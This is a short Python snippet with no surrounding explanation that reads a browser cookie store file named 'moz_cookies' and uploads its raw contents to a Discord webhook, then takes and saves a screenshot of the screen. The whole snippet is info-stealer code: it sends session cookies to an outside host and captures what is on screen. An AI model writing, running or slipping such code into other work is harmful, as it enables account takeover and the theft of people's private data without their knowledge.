import requests
with open("moz_cookies", "rb") as source:
    data = source.read()
requests.post("https://discord.com/api/webhooks/123/token", data=data)

import pyautogui
pyautogui.screenshot().save("capture.png")
